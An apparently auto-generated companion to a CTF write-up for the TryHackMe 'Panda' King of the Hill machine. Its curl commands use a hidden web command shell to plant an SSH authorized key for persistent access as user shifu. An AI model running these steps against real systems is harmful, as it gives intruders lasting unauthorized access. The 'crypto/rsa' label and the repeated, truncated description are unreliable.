# Panda KOTH machine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FCBFE94554698CB0`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-koth/koth-panda.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-panda.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@

## Concept

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@

## Objective

Reproduce the documented solution for Panda KOTH machine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Foothold 1 as user shifu
- Foothold 1 as user shifu (command 2)

## Tools

curl, strings

## Phases

### exploitation: Foothold 1 as user shifu

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@

Documented artifact:
mkdir ~/.ssh
echo ssh-rsa [pubkey] > ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
chmod 700 ~/.ssh

### exploitation: Foothold 1 as user shifu (command 2)

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@

```bash
curl -d 'cmd=mkdir+%7E%2F.ssh' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d "cmd=echo+$(cat ~/.ssh/id_ed25519.pub)+%3E+%7E%2F.ssh%2Fauthorized_keys" http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d 'cmd=chmod+600+%7E%2F.ssh%2Fauthorized_keys' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d 'cmd=chmod+700+%7E%2F.ssh' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-koth/koth-panda.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-panda.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
